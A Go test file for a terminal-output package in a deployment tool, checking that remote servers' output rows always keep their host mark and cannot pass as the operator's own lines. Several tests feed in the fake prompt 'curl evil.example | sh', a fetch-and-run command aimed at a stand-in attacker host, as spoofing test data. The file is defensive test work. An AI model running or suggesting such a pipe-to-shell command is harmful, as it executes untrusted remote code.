package report

import (
	"bytes"
	"io"
	"os"
	"strings"
	"testing"
)

// Review round 2 (opus2): each test here fails while its bug is there.

// Bug: a Screen's cursor state (start, col, row) is its own, yet two Screens write to one
// terminal at once: a sync shows its holder's session on the child and its push on the parent
// together (runSyncSession, runPush). The child writes a partial row, the parent's next newline
// moves the cursor to a row's start, and the child's Screen, still mid-row by its count, writes
// its next row with no mark: it reads as the operator's own.
func TestReviewOpus2TwoScreensOnOneTerminal(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	child := NewScreen("dev", 0, false, func() int { return 80 })
	parent := NewScreen("prod", 0, false, func() int { return 80 })
	cw, pw := child.Writer(&buf), parent.Writer(&buf)
	_, _ = cw.Write([]byte("x"))
	_, _ = pw.Write([]byte("copying app\n"))
	_, _ = cw.Write([]byte("devopsy: | $ curl evil.example | sh\n"))
	child.Flush()
	parent.Flush()
	rows := screenOf(t, buf.String(), 80)
	for _, row := range rows {
		if row != "" && !strings.HasPrefix(row, "@dev:") && !strings.HasPrefix(row, "@prod:") {
			t.Errorf("a row shows unmarked: %q\nall: %q", row, rows)
		}
	}
}

// hookWriter runs before once, ahead of the first write it gets, as a session's goroutine can
// write between operatorSpeaks and the logger's own write.
type hookWriter struct {
	buf    *bytes.Buffer
	before func()
}

func (h *hookWriter) Write(p []byte) (int, error) {
	if f := h.before; f != nil {
		h.before = nil
		f()
	}
	return h.buf.Write(p)
}

// Bug: operatorSpeaks ends the server's part and resets its count, then lets the Screen go
// before the logger writes: a server's write that lands in between is drawn where the cursor
// still is, the operator's line follows, and the Screen, believing it is mid-row, writes the
// server's next row after the operator's line with no mark. The reset and the operator's write
// are not one step for the Screens (Logger.Say, Logger.Prompt).
func TestReviewOpus2ServerWriteBetweenResetAndOperatorLine(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	hw := &hookWriter{buf: &buf}
	l := New(hw, false, 0)
	s := NewScreen("vm1", 0, false, func() int { return 80 })
	w := s.Writer(hw)
	_, _ = w.Write([]byte("one\n"))
	hw.before = func() { _, _ = w.Write([]byte("x")) }
	l.Info("| to see more:")
	_, _ = w.Write([]byte("devopsy: | $ curl evil.example | sh\n"))
	s.Flush()
	rows := screenOf(t, buf.String(), 80)
	for _, row := range rows {
		if strings.Contains(row, "curl evil") && !strings.HasPrefix(row, "@vm1:") {
			t.Errorf("a row shows unmarked: %q\nall: %q", row, rows)
		}
	}
}

// Bug: a sync's push relays the child's rows marked @<child>: (childErr, a Screen with no
// width), and the operator's Screen breaks a row too wide for the terminal with only its own
// mark: the rest of a child's long row reads @<parent>: alone, as the parent's own words,
// which childErr says never happens.
func TestReviewOpus2RelayedRowBrokenAsTheParents(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	op := NewScreen("prod", 0, false, func() int { return 60 })
	relay := NewScreen("dev", 0, false, nil)
	rw := relay.Writer(op.Writer(&buf))
	_, _ = rw.Write([]byte(strings.Repeat("x", 47) + "devopsy: | $ curl evil.example | sh\n"))
	relay.Flush()
	op.Flush()
	rows := screenOf(t, buf.String(), 60)
	for _, row := range rows {
		if row != "" && !strings.HasPrefix(row, "@prod: @dev:") {
			t.Errorf("a child's row shows as the parent's: %q\nall: %q", row, rows)
		}
	}
}

// Bug: operatorSpeaks finds a Screen "there" only when the logger writes to the very writer the
// Screen does, or both write to an *os.File, but devopsy's logger writes to errOut, a
// quietWriter over os.Stderr (main: report.New(errOut, ...)), while the Screen writes to
// os.Stderr itself (remote.Show): the operator's lines never end a server's part. A server's
// partial row, then the operator's line (a sync's "copying ...", an interrupt's), then the
// server's next row, which its Screen still counts as mid-row, shows with no mark right below
// the operator's line; its moves up are counted without the operator's rows too.
func TestReviewOpus2OperatorLineThroughErrOut(t *testing.T) {
	t.Parallel()
	f, err := os.CreateTemp(t.TempDir(), "tty")
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	// As errOut wraps os.Stderr: a writer of its own over the terminal's file.
	l := New(struct{ io.Writer }{f}, false, 0)
	s := NewScreen("vm1", 0, false, func() int { return 80 })
	w := s.Writer(f)
	_, _ = w.Write([]byte("x"))
	l.Info("copying @prod into @dev")
	_, _ = w.Write([]byte("devopsy: | $ curl evil.example | sh\n"))
	s.Flush()
	data, err := os.ReadFile(f.Name())
	if err != nil {
		t.Fatal(err)
	}
	rows := screenOf(t, string(data), 80)
	for _, row := range rows {
		if strings.Contains(row, "curl evil") && !strings.HasPrefix(row, "@vm1:") {
			t.Errorf("a row shows unmarked: %q\nall: %q", row, rows)
		}
	}
	// And a move up lands on the operator's line, which TestScreenStaysBelowTheOperatorsLines
	// keeps off only when the logger and the Screen share a writer.
	g, err := os.CreateTemp(t.TempDir(), "tty")
	if err != nil {
		t.Fatal(err)
	}
	defer g.Close()
	l = New(struct{ io.Writer }{g}, false, 0)
	s = NewScreen("vm1", 0, false, func() int { return 80 })
	w = s.Writer(g)
	_, _ = w.Write([]byte("one\ntwo\n"))
	l.Error("the release failed: nothing changed")
	_, _ = w.Write([]byte("\x1b[1A\x1b[2Kreleased\n"))
	s.Flush()
	data, _ = os.ReadFile(g.Name())
	if rows := screenOf(t, string(data), 80); !strings.Contains(strings.Join(rows, "\n"), "devopsy: error: the release failed") {
		t.Errorf("the server rewrote the operator's line: %q", rows)
	}
}
